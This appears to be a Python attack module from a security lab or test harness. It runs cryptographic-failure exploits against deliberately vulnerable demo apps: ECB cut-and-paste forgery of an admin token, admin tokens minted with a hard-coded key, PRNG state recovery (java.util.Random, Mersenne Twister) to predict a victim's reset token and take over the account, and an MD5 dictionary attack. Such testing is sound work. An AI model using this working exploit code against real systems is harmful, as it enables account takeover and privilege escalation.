"""The A04 attacks, written once and run against every target (in-process, uvicorn, Spring Boot).

Author: Animesh Kumar Dubey

* ``ecb_cut_and_paste``: two crafted e-mail addresses give ciphertext blocks that assemble into a
  valid ``role=admin`` token without the key.
* ``hardcoded_key``: the key from the published source mints an admin token directly.
* ``predict_reset_token``: collect invite codes, recover the generator's state (Java's
  ``java.util.Random`` from 2 outputs, Python's Mersenne Twister from 624), compute the
  victim's reset token and take over the account. The attacker does not need to know which language.
* ``crack_leaked_hashes`` (offline, given a leaked user table): a 30-word dictionary against the hashes.
"""

from __future__ import annotations

import base64
import hashlib
import random

from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

VICTIM = "victim@shop.example"
LEAKED_SOURCE_KEY = b"dev-only-key-16b"  # read from the vulnerable source code / jar
WORDLIST = ["123456", "password", "123456789", "12345678", "qwerty", "abc123", "111111", "letmein", "iloveyou",
            "admin", "welcome", "monkey", "dragon", "football", "sunshine", "princess", "shadow", "master",
            "Summer2026!", "Winter2025!", "P@ssw0rd", "passw0rd", "trustno1", "baseball", "superman",
            "hunter2", "michael", "charlie", "jennifer", "zaq12wsx"]


# --- ECB ---------------------------------------------------------------------------------------
def ecb_cut_and_paste(client, ctx: dict) -> tuple[bool, dict]:
    """Block 1 of token A is 'admin' + PKCS#7 padding; blocks 0-1 of token B end in 'role='."""
    pw = "a-long-test-password"
    block_maker = "A" * 10 + "admin" + "\x0b" * 11      # 'email=' (6) + 10 A's fill block 0
    aligner = "mal@evil.test"                            # 6 + 13 + len('&uid=10&role=') 13 = 32
    tokens = []
    for email in (block_maker, aligner):
        client.post("/register", json={"email": email, "password": pw})
        r = client.post("/login", json={"email": email, "password": pw})
        tokens.append(base64.urlsafe_b64decode(r.json()["profile"]))
    forged = base64.urlsafe_b64encode(tokens[1][:32] + tokens[0][16:32]).decode()
    r = client.get("/me", headers={"X-Profile": forged})
    role = r.json().get("role") if r.status_code == 200 else None
    return role == "admin", {"status": r.status_code, "role": role}


def ecb_equal_blocks(client, ctx: dict) -> tuple[bool, dict]:
    """The pattern leak: two identical 16-byte plaintext blocks give two identical ciphertext blocks."""
    email = "B" * 10 + "C" * 32
    client.post("/register", json={"email": email, "password": "a-long-test-password"})
    raw = base64.urlsafe_b64decode(client.post("/login", json={"email": email, "password": "a-long-test-password"})
                                   .json()["profile"])
    blocks = [raw[i:i + 16] for i in range(0, len(raw), 16)]
    return len(set(blocks)) < len(blocks), {"blocks": len(blocks), "distinct": len(set(blocks))}


# --- hard-coded key ------------------------------------------------------------------------------
def hardcoded_key(client, ctx: dict) -> tuple[bool, dict]:
    padder = padding.PKCS7(128).padder()
    data = padder.update(f"email={VICTIM}&uid=1&role=admin".encode()) + padder.finalize()
    enc = Cipher(algorithms.AES(LEAKED_SOURCE_KEY), modes.ECB()).encryptor()  # nosemgrep
    forged = base64.urlsafe_b64encode(enc.update(data) + enc.finalize()).decode()
    r = client.get("/me", headers={"X-Profile": forged})
    role = r.json().get("role") if r.status_code == 200 else None
    return role == "admin", {"status": r.status_code, "role": role}


# --- predictable tokens ---------------------------------------------------------------------------
MULT, ADD, MASK = 0x5DEECE66D, 0xB, (1 << 48) - 1


def java_random_state(o1: int, o2: int) -> int | None:
    """java.util.Random: next(32) returns the top 32 of 48 state bits; brute-force the low 16."""
    for low in range(1 << 16):
        seed = (o1 << 16) | low
        if (((seed * MULT + ADD) & MASK) >> 16) == o2:
            return (seed * MULT + ADD) & MASK
    return None


def java_next(state: int) -> tuple[int, int]:
    state = (state * MULT + ADD) & MASK
    return state, state >> 16


def untemper(y: int) -> int:
    """Invert MT19937's output tempering, so 624 outputs give back the 624 state words."""
    y ^= y >> 18
    y ^= (y << 15) & 0xEFC60000
    x = y
    for _ in range(5):
        x = y ^ ((x << 7) & 0x9D2C5680)
    y = x & 0xFFFFFFFF
    x = y
    for _ in range(3):
        x = y ^ (x >> 11)
    return x & 0xFFFFFFFF


def words(token: str) -> list[int]:
    return [int(token[i:i + 8], 16) for i in range(0, 32, 8)] if len(token) == 32 else []


def predict_reset_token(client, ctx: dict) -> tuple[bool, dict]:
    first = words(client.post("/invites").json()["code"])
    predicted, method = None, None
    if first:
        state = java_random_state(first[0], first[1])
        if state is not None:
            s, out = state, []
            for _ in range(2 + 4):
                s, w = java_next(s)
                out.append(w)
            if out[:2] == first[2:]:
                predicted, method = "".join(f"{w:08x}" for w in out[2:]), "java.util.Random"
        if predicted is None:
            observed = list(first)
            while len(observed) < 624:
                observed += words(client.post("/invites").json()["code"])
            clone = random.Random()
            clone.setstate((3, tuple(untemper(w) for w in observed[:624]) + (624,), None))
            for _ in observed[624:]:
                clone.getrandbits(32)
            predicted, method = "".join(f"{clone.getrandbits(32):08x}" for _ in range(4)), "Mersenne Twister"
    client.post("/password-reset", json={"email": VICTIM})
    guess = predicted or "0" * 32
    r = client.post("/password-reset/confirm", json={"email": VICTIM, "token": guess, "new_password": "attacker-owns-it"})
    taken = r.status_code == 200 and client.post(
        "/login", json={"email": VICTIM, "password": "attacker-owns-it"}).status_code == 200
    return taken, {"status": r.status_code, "method": method if taken else None}


HTTP_ATTACKS = {"ecb_cut_and_paste": ecb_cut_and_paste, "ecb_equal_blocks": ecb_equal_blocks,
                "hardcoded_key": hardcoded_key, "predict_reset_token": predict_reset_token}


def run_http(make_client, ctx: dict) -> dict:
    results = {}
    for name, attack in HTTP_ATTACKS.items():
        with make_client() as client:
            ok, evidence = attack(client, ctx)
        results[name] = {"succeeded": ok, **evidence}
    return results


# --- offline: a leaked table -----------------------------------------------------------------------
def crack(hashes: dict[str, str], verify) -> dict[str, str]:
    """Dictionary attack: every word against every hash, with the app's own verify function."""
    found = {}
    for email, stored in hashes.items():
        for word in WORDLIST:
            if verify(word, stored):
                found[email] = word
                break
    return found


def md5_verify(word: str, stored: str) -> bool:
    return hashlib.md5(word.encode()).hexdigest() == stored
